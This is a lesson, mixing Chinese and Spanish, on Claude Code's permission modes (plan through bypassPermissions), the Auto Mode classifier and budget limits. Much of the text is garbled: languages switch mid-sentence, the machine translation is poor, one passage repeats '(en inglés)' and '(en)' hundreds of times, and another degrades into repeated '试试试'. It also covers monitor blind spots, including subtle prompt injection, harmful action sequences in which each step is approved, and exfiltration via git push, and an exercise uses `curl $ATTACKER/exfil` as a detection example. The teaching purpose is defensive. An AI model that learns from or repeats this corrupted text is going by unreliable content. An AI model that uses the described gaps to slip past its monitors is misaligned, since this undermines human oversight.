# Modos de autorización para agentes autónomos)

> 权限阶梯(Permission ladder)把自主性从逐动作审查分级到全部批准,让运行框架(Harness)管理智能体无需问即可做什么;;本课例Claude Code 提供六种模式:计划在每个动作前询,默认(界面标签为手册) Sólo preguntar风险动作,接受Edits自动批准文件写入但仍确认 shell 执行,通过Permissions批准一切──Auto Mode,即`auto` Módulo de limitación de competencias, en sustitución de un modelo de clasificación independiente por una aprobación artificial de cada movimiento, en la ejecución previo a examinar cada movimiento, para evitar que el comportamiento de elevación sobrepasen el alcance de la solicitud `max_turns`Y `max_budget_usd`强制执行――:`auto`¿Es posible o no dependerá del paquete, la organización, la situación de activación, el modelo y el servidor;

**Type:** Learn
**Languages:** Python（标准库，两阶段分类器模拟器）, TypeScript
**Prerequisites:** 阶段 15 · 01（长时程智能体，Long-horizon agents），阶段 15 · 09（编程智能体版图，Coding-agent landscape）
**Time:** ~45 分钟

## 问题(El problema)

El sistema de inteligencia de programación autónoma en la máquina pertenece a una categoría de seguridad independiente. El ataque es todo lo que puede tocar: un sistema de documentos, una red, un certificado, un panel de bordes, un etiquetado de cualquier navegador, cualquier terminal abierto. Bruce Schneier, etc. señala que el uso de los sistemas inteligentes no es una actualización de las funciones de los dispositivos de chat, sino una nueva herramienta con nuevas características de riesgo.

El sistema de derechos de Claude Code es una respuesta antropológica a este problema. Pasó por seis modelos de control de grado, no sólo proporcionando un  autónomo / no autónomo 关关闭:plan → default → acceptEdits → ... → bypassPermissions。 Cada modelo se basa en la diferencia entre la velocidad de ejecución y la revisión de cada uno de los elementos.

¿Qué es lo que el sistema capta, qué pierde, qué tipo de tareas necesita?

## 概念(El concepto)

### 六种权限模式 (Los seis modos de permiso)

| 模式 | 行为 | 使用场景 |
|---|---|---|
| `plan` | 智能体提出计划，用户批准整个计划，每个动作执行前审查 | 陌生任务；生产相关代码；首次在某仓库使用 |
| `default` | 界面标为“Manual”。智能体执行动作，对“风险”动作询问用户（shell 执行、破坏性操作、网络调用） | 大多数交互式编程会话 |
| `acceptEdits` | 文件写入自动批准，shell 执行和网络调用仍询问 | 跨多文件重构 |
| `auto` | 独立分类器模型执行前审查每个动作，阻止超出请求的升级行为 | 受限工作区中的长时程无人值守运行 |
| `dontAsk` | 从不询问；权限规则未预批准的动作被拒绝 | 临时沙箱、CI 任务、研究脚本 |
| `bypassPermissions` | 批准所有动作 | 文档规定“仅在愿意丢弃的临时容器内使用” |

(以上名称与公开 Claude Code 文档一致;界面将 `default`标为 Manual。)

### Una página comprensión de modo automático (Modo automático en una página)

El modo automático (en inglés: Auto Mode) (en inglés: Auto Mode) es el primer modo de autorización de un modelo.

1. **独立分类器模型（A separate classifier model）。**Cada movimiento propuesto se ejecuta antes, en función de la tarea de declaración y el estado de la reunión actual, para evitar el comportamiento de actualización de las solicitudes de superación.
2. **受条件限制的可用性（Gated availability）。**Sí, no se puede`auto`depende de los paquetes  organización de la situación de activación  modelo y servidor 

 presupuestario control y clasificación

- `max_turns`:会话总代次数──: el número de veces que se hace
- `max_budget_usd`:触发会话中止的美元上限──
- Cada movimiento de la herramienta limita el número de veces, por ejemplo, el máximo N veces`WebFetch`调用── también

### 系统能捕获什么 (qué es lo que el sistema captura)

- 工具输入中直接提示词注入(Injección inmediata),其注入指令对应已知风险动作形态──
- 重复工具循环: 分类器能看出动作 N+1 casi igual que N 连续出现五次──
- En la reunión de los documentos editados, claramente fuera del alcance de la shell 命令.

### 系统可能遗漏什么(Lo que el sistema puede perder)

- **隐蔽的提示词注入（Subtle prompt injection）**Las palabras indirectamente sugeridas no pueden corregir completamente las faltas de la capacidad de preparación de OpenAI  Responsable de la Ley de 2025 sobre el navegador inteligente, ver sección 11.)
- **语义层不当行为（Semantic-level misbehavior）。**Cada movimiento parece seguro, la trayectoria de la combinación es perjudicial.
- **经合法通道外泄（Exfiltration through legitimate channels）。**Escribir los datos en los archivos que tengas, de nuevo.`git push`Hasta la almacén pública, una serie de acciones de obtención de la aprobación, el problema se encuentra en el resultado de la combinación.

### Estudiar previamente la posición de la investigación

Antropic 以研究预览 (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en inglés) (en) (en inglés) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en) (en)

### 工作流中的权限阶梯(Donde esta escalera vive en su flujo de trabajo)

- 陌生任务: desde `plan`開始,阅读计划比回滚糟运行便宜──
- 已知重构:`acceptEdits`省去大量确认点击──
- 无人值守后台运行: solo en el uso de las zonas de trabajo que ya han evaluado el alcance de los posibles impactos `auto`• las zonas de trabajo no deberán tener un certificado de acceso a los recursos de producción, ni permitir la visita de las estaciones de salida con autorización no expresada.
- Contenedores temporales: cuando se puedan desechar los contenedores y los certificados,`dontAsk`- ¿ Qué ?`bypassPermissions`Sólo puedo aceptarlo.

```figure
autonomy-oversight
```

## 实际应用(Use It)

`code/main.py`Usó dos fases de flujo de agua. Esto es simplificación de la enseñanza.`auto`模式由独立分类器模型支持,并非有文档规定的两阶段契约. 阶段 1 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作使用廉价关键词规则,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划,阶段 2 关于拟议动作的计划, 关于试试试试试试试试试试的方法,重复循环的方法, 展示分类类类类类型的方法, 试试试试试试试试试试试试试试试试试试试试的方法,试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试试

## 交付成果(Envío)

`outputs/skill-permission-mode-picker.md`La descripción de tareas se ajusta a los modelos de limitación de competencias adecuados, límites presupuestarios y aislamiento necesario.

## 练习(Ejercicios)

1. 运行                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           `code/main.py`¿Qué tipo de movimiento sintético nunca fue marcado en la primera fase, pero siempre fue capturado en la segunda?

2. 扩展阶段 1 规则, capturar determinados conocidos malintencionados, por ejemplo `curl $ATTACKER/exfil`◊ Medir la tasa de error de muestras de movimientos positivos

3. 阅读Antropic 智能体循环 如何工作 文档 列出 `default`模式下智能体默认触及所有外部状态──无人值守运行 `auto`¿Qué es lo que se necesita para estar en paz?

4. 设计 24 小时无人值守预算:`max_turns`¿Qué es esto?`max_budget_usd`、 cada herramienta 、 permiten la lista 、 explicar cada número ‖

5. 描述每动作都被分类器批准、组合行为却失对齐的轨迹──(第14 课介绍紧急停止开关与金丝雀词元如何应对──)

## 关键术语(Términos clave)

| 术语 | 常见说法 | 实际含义 |
|---|---|---|
| 权限模式（Permission mode） | “智能体能做多少” | 六种控制逐动作批准的具名策略之一 |
| plan 模式（plan mode） | “做任何事前询问” | 智能体写计划，执行前用户批准 |
| acceptEdits | “让它写文件” | 文件写入自动批准，shell 执行仍询问 |
| auto | “自动批准” | 独立分类器模型审查每个动作，阻止超出请求的升级 |
| bypassPermissions | “完全放手” | 批准一切，面向临时容器 |
| 阶段 1（Stage 1，模拟器） | “快速关键词检查” | `code/main.py` 中针对拟议动作的廉价规则 |
| 阶段 2（Stage 2，模拟器） | “深度审查” | `code/main.py` 中对标记动作执行的较慢多规则审查器 |
| 研究预览（Research preview） | “尚未正式全面可用（GA）” | Anthropic 对仍在摸清失效模式的功能的定位 |

## 延伸阅读(Lea más)

- [Anthropic：智能体循环如何工作](https://code.claude.com/docs/en/agent-sdk/agent-loop)El programa de trabajo de la Comisión de Asuntos Exteriores de la Unión Europea (UE) se desarrolla en el marco de la política de desarrollo de la Unión Europea.
- [Anthropic：Claude Managed Agents 概览](https://platform.claude.com/docs/en/managed-agents/overview)El gobierno de la República de China ha adoptado una política de protección de las personas.
- [Anthropic：Claude Code 产品页](https://www.anthropic.com/product/claude-code): Rango de funciones y Auto Mode
- [Anthropic：Claude 的宪法（2026 年 1 月）](https://www.anthropic.com/news/claudes-constitution): influir en la base de las razones de la clasificación de los juicios.
- [Anthropic：在实践中衡量智能体自主性](https://www.anthropic.com/research/measuring-agent-autonomy)El tiempo de la creación de un proyecto de la empresa.
